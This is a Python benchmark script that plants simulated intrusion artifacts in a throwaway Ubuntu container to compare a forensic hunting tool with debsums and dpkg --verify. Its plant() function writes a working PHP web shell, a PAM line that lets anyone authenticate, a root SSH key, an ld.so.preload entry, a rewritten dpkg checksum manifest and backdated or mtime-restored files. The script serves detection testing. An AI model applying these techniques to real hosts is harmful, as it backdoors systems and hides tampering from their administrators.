"""No baseline: argus hunt vs debsums and dpkg --verify on the same planted Ubuntu box.

Runs only as root inside a throwaway container. Nothing was baselined, which is the point:

1. **Before the incident**, the box lives a normal life: nginx, php-fpm and debsums are
   installed, a site is deployed, a nginx conffile is edited, a ``deploy`` user gets an SSH key,
   and an admin adds a systemd unit, a root crontab and a tool under ``/usr/local``.
2. **The incident window opens** (``--since``). More legitimate churn arrives (another
   package), then inert attacks are planted, each a technique responders find on real hosts:

   ============================================  ==============================================
   modified package binary, mtime restored       ``/usr/bin/yes``
   trojaned setuid binary + rewritten manifest   ``/usr/bin/passwd`` and ``passwd.md5sums``
   preload library no package installed          ``/usr/lib/<triplet>/libnss_cache.so.2``
   dynamic linker preload                        ``/etc/ld.so.preload``
   web shell in uploads                          ``/var/www/html/wp-content/uploads/.../avatar.jpg.php``
   root SSH key                                  ``/root/.ssh/authorized_keys``
   setuid binary in a hidden tmp directory       ``/var/tmp/.font-unix/.sd``
   systemd unit starting it                      ``/etc/systemd/system/dbus-org.freedesktop.resolve2.service``
   backdated cron entry (benign-looking)         ``/etc/cron.d/e2scrub-hourly``
   PAM backdoor                                  ``/etc/pam.d/common-auth``
   ============================================  ==============================================

3. ``debsums -s``, ``dpkg --verify`` and ``argus hunt / --since`` run on the same tree. For
   each: lines of output, which planted paths appear, where, and how long it took.

Then ``--offline ROOT --merge FILE`` hunts the same box from outside (another container that
shares its PID namespace reads it through ``/proc/1/root``): the code path of a mounted disk image.

Every planted file is inert: no listener, no payload, unroutable documentation IPs. The setuid
"shell" is a copy of ``/usr/bin/true``.
"""

from __future__ import annotations

import argparse
import json
import os
import shutil
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
OUT = ROOT / "bench" / "results" / "hunt.json"
PACKAGES_BEFORE = ("nginx", "php-fpm", "debsums")
PACKAGES_DURING = ("htop",)
_SLACK_S = 130  # argus's manifest check allows 120 s between a package's .list and its files
_BURST_GAP_S = 75  # argus treats 20+ files with old mtimes inside one minute as an unpacked archive


def _triplet() -> str:
    for d in sorted(Path("/usr/lib").glob("*-linux-gnu")):
        if d.is_dir():
            return d.name
    return "x86_64-linux-gnu"


TRIPLET = _triplet()
ATTACKS: tuple[tuple[str, str], ...] = (
    ("modified package binary, mtime restored", "/usr/bin/yes"),
    ("trojaned setuid binary", "/usr/bin/passwd"),
    ("dpkg manifest rewritten to hide it", "/var/lib/dpkg/info/passwd.md5sums"),
    ("preload library no package installed", f"/usr/lib/{TRIPLET}/libnss_cache.so.2"),
    ("dynamic linker preload", "/etc/ld.so.preload"),
    ("web shell in uploads", "/var/www/html/wp-content/uploads/2026/11/avatar.jpg.php"),
    ("root SSH key", "/root/.ssh/authorized_keys"),
    ("setuid binary in a hidden tmp directory", "/var/tmp/.font-unix/.sd"),
    ("systemd unit starting it", "/etc/systemd/system/dbus-org.freedesktop.resolve2.service"),
    ("backdated cron entry", "/etc/cron.d/e2scrub-hourly"),
    ("PAM backdoor", "/etc/pam.d/common-auth"),
)
PATHS = [p for _, p in ATTACKS]
APT = dict(os.environ, DEBIAN_FRONTEND="noninteractive")
# The checkout itself (its tests carry inert attack strings) isn't part of the box being hunted.
SRC = "/" + ROOT.relative_to(ROOT.anchor).as_posix()


def sh(*cmd: str, check: bool = True, env: dict | None = None) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, capture_output=True, text=True, check=check, env=env)


def in_container() -> bool:
    if Path("/.dockerenv").exists() or Path("/run/.containerenv").exists():
        return True
    try:
        return any(w in Path("/proc/1/cgroup").read_text() for w in ("docker", "containerd", "kubepods", "lxc"))
    except OSError:
        return False


def argus_hunt(root: str, since: str | None, *extra: str) -> tuple[dict, float]:
    env = dict(os.environ, PYTHONPATH=str(ROOT), NO_COLOR="1")
    window = ("--since", since) if since else ()
    t0 = time.perf_counter()
    r = sh(sys.executable, "-m", "argus", "hunt", root, "--json", *window, "-i", SRC, *extra, check=False, env=env)
    took = time.perf_counter() - t0
    if r.returncode == 3:
        raise SystemExit(f"argus hunt failed: {r.stderr}")
    return json.loads(r.stdout), took


def score_argus(data: dict, took: float, prefix: str = "") -> dict:
    """``prefix`` maps a path as the hunted root saw it back to its place on the box."""
    findings = data["findings"]
    rank = {"/" + f["path"]: i for i, f in enumerate(findings, 1)}
    sev = {"/" + f["path"]: f["severity"] for f in findings}
    high = ["/" + f["path"] for f in findings if f["severity"] in ("high", "critical")]
    return {
        "version": data.get("argus", "?"),
        "findings": len(findings),
        "shown": sum(f["severity"] != "low" for f in findings),
        "high_or_worse": len(high),
        "found": sum(sev.get(p) in ("high", "critical") for p in PATHS),
        "ranks": [rank.get(p) for p in PATHS],
        "severities": [sev.get(p) for p in PATHS],
        "false_high": sorted(p for p in high if p not in PATHS),
        "false_high_count": sum(p not in PATHS for p in high),
        "verified": data.get("verified"),
        "files": data.get("files"),
        "s": round(took, 1),
    }


def score_lines(name: str, lines: list[str], took: float) -> dict:
    def where(path: str) -> int | None:
        for i, line in enumerate(lines, 1):
            if line.rstrip().endswith(path) or f" {path} " in line + " ":
                return i
        return None

    ranks = [where(p) for p in PATHS]
    return {
        "tool": name,
        "lines": len(lines),
        "found": sum(r is not None for r in ranks),
        "ranks": ranks,
        "s": round(took, 1),
    }


def churn_before() -> None:
    sh("apt-get", "install", "-y", "-qq", *PACKAGES_BEFORE, env=APT)
    site = Path("/etc/nginx/sites-available/default")
    site.write_text(site.read_text().replace("index index.html", "index index.php index.html"))
    www = Path("/var/www/html")
    for rel, body in {
        "index.php": "<?php require __DIR__ . '/wp-blog-header.php';\n",
        "wp-blog-header.php": "<?php /* loads the site */ echo 'hello';\n",
        "wp-content/uploads/2026/11/team.jpg": "\xff\xd8\xff\xe0 not really a jpeg",
        "wp-content/themes/plain/style.css": "body { margin: 0 }\n",
    }.items():
        p = www / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body)
    sh("useradd", "-m", "-s", "/bin/bash", "deploy")
    ssh = Path("/home/deploy/.ssh")
    ssh.mkdir(mode=0o700)
    (ssh / "authorized_keys").write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDeployKeyBenchOnly deploy@ci\n")
    shutil.copy2("/usr/bin/true", "/usr/local/bin/app")
    Path("/etc/systemd/system/app.service").write_text(
        "[Unit]\nDescription=site worker\n[Service]\nExecStart=/usr/local/bin/app serve\n"
        "[Install]\nWantedBy=multi-user.target\n"
    )
    cron = Path("/var/spool/cron/crontabs")
    cron.mkdir(parents=True, exist_ok=True)
    (cron / "root").write_text("0 2 * * * /usr/local/bin/app backup\n")


def plant() -> None:
    # 1. A package binary changed in place, mtime put back.
    st = os.stat("/usr/bin/yes")
    with open("/usr/bin/yes", "ab") as fh:
        fh.write(b"\0argus-bench-implant\0")
    os.utime("/usr/bin/yes", ns=(st.st_atime_ns, st.st_mtime_ns))
    # 2. A setuid binary swapped, and dpkg's manifest rewritten so debsums and dpkg --verify agree with it.
    st = os.stat("/usr/bin/passwd")
    with open("/usr/bin/passwd", "ab") as fh:
        fh.write(b"\0argus-bench-implant\0")
    os.utime("/usr/bin/passwd", ns=(st.st_atime_ns, st.st_mtime_ns))
    import hashlib

    new = hashlib.md5(Path("/usr/bin/passwd").read_bytes(), usedforsecurity=False).hexdigest()
    sums = Path("/var/lib/dpkg/info/passwd.md5sums")
    sums.write_text("".join(new + line[32:] + "\n" if line.endswith(" usr/bin/passwd") else line + "\n"
                            for line in sums.read_text().splitlines()))  # fmt: skip
    # 3. A web shell disguised as an upload.
    shell = Path(ATTACKS[5][1])
    shell.write_text("<?php system($_GET['c']); ?>\n")
    # 4. A root SSH key.
    key = Path("/root/.ssh/authorized_keys")
    key.parent.mkdir(mode=0o700, exist_ok=True)
    key.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBenchOnlyNotARealKey ops@198.51.100.7\n")
    # 5. A setuid binary in a hidden tmp directory (a copy of /usr/bin/true) and a unit that starts it.
    hide = Path("/var/tmp/.font-unix")
    hide.mkdir(exist_ok=True)
    shutil.copy2("/usr/bin/true", hide / ".sd")
    os.chmod(hide / ".sd", 0o4755)  # noqa: S103 - the planted setuid file, in a throwaway container
    unit = Path(ATTACKS[8][1])
    unit.write_text("[Unit]\nDescription=Resolver helper\n[Service]\nExecStart=/var/tmp/.font-unix/.sd\n"
                    "[Install]\nWantedBy=multi-user.target\n")  # fmt: skip
    wants = Path("/etc/systemd/system/multi-user.target.wants")
    wants.mkdir(exist_ok=True)
    (wants / unit.name).symlink_to(unit)
    # 6. A cron entry that looks routine, backdated to blend in with the 2024 package files.
    cron = Path("/etc/cron.d/e2scrub-hourly")
    cron.write_text("17 * * * * root test -x /usr/sbin/e2scrub_all && /usr/sbin/e2scrub_all -A -r\n")
    old = datetime(2024, 4, 8, 12, 0, tzinfo=timezone.utc).timestamp()
    os.utime(cron, (old, old))
    # 7. PAM: anyone gets in.
    pam = Path("/etc/pam.d/common-auth")
    pam.write_text("auth sufficient pam_permit.so\n" + pam.read_text())
    # 8. Last, because every later program will warn about it: a preload of a library nobody installed.
    lib = Path(ATTACKS[3][1])
    lib.write_bytes(b"\x7fELF\x02\x01\x01" + b"\0" * 57 + b"argus-bench-inert-library")
    Path("/etc/ld.so.preload").write_text(f"{lib}\n")


def main(argv=None) -> int:
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument("--out", default=str(OUT))
    p.add_argument("--offline", metavar="ROOT", help="hunt an already-planted box from outside, through ROOT")
    p.add_argument("--merge", metavar="FILE", help="with --offline: add the result to this JSON")
    args = p.parse_args(argv)

    if args.offline:
        saved = json.loads(Path(args.merge).read_text())
        data, took = argus_hunt(args.offline, saved["since"], "--sysroot", args.offline)
        saved["offline"] = score_argus(data, took)
        Path(args.merge).write_text(json.dumps(saved, indent=2) + "\n", encoding="utf-8")
        print(json.dumps(saved["offline"], indent=2))
        return 0

    if not in_container() or os.geteuid() != 0:
        print("hunt.py installs packages and plants files in /usr and /etc: run it as root in a throwaway container")
        return 3
    os_name = next(
        (
            ln.split("=", 1)[1].strip('"')
            for ln in Path("/etc/os-release").read_text().splitlines()
            if ln.startswith("PRETTY_NAME=")
        ),
        "unknown",
    )

    print("before: apt-get install " + " ".join(PACKAGES_BEFORE) + " and an admin's usual changes ...", flush=True)
    sh("apt-get", "update", "-qq", env=APT)
    churn_before()
    time.sleep(2)
    since_ns = time.time_ns() - 10**9
    since = datetime.fromtimestamp(since_ns / 1e9, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    print(f"window opens {since}: apt-get install " + " ".join(PACKAGES_DURING) + " ...", flush=True)
    sh("apt-get", "install", "-y", "-qq", *PACKAGES_DURING, env=APT)
    # Real intrusions don't land in the same minute as a 4,000-file apt run (argus would read the plants as part
    # of that unpacked archive: see docs/hunt.md), nor right after the trojaned package was installed.
    listed = os.stat("/var/lib/dpkg/info/passwd.list").st_ctime
    wait = max(_BURST_GAP_S, listed + _SLACK_S - time.time())
    print(f"waiting {wait:.0f} s so the plants don't share a minute with the install ...", flush=True)
    time.sleep(wait)
    print("planting ...", flush=True)
    plant()

    print("debsums -s ...", flush=True)
    t0 = time.perf_counter()
    r = sh("debsums", "-s", check=False)
    debsums = score_lines(
        "debsums -s", [ln for ln in (r.stdout + r.stderr).splitlines() if "ld.so" not in ln], time.perf_counter() - t0
    )
    debsums["version"] = sh("dpkg-query", "-W", "-f=${Version}", "debsums", check=False).stdout

    print("dpkg --verify ...", flush=True)
    t0 = time.perf_counter()
    r = sh("dpkg", "--verify", check=False)
    verify = score_lines("dpkg --verify", [ln for ln in r.stdout.splitlines() if ln.strip()], time.perf_counter() - t0)
    verify["version"] = sh("dpkg-query", "-W", "-f=${Version}", "dpkg", check=False).stdout

    print("argus hunt / --since ...", flush=True)
    data, took = argus_hunt("/", since)
    plain, plain_took = argus_hunt("/", None)  # what a responder gets without knowing when it started

    result = {
        "os": os_name,
        "since": since,
        "packages": {"before": list(PACKAGES_BEFORE), "during": list(PACKAGES_DURING)},
        "attacks": [{"name": n, "path": p} for n, p in ATTACKS],
        "n": len(ATTACKS),
        "debsums": debsums,
        "dpkg_verify": verify,
        "argus": score_argus(data, took),
        "argus_no_window": {
            k: v
            for k, v in score_argus(plain, plain_took).items()
            if k in ("found", "high_or_worse", "false_high", "severities")
        },
    }
    Path(args.out).parent.mkdir(parents=True, exist_ok=True)
    Path(args.out).write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    print(json.dumps({k: result[k] for k in ("debsums", "dpkg_verify", "argus", "argus_no_window")}, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
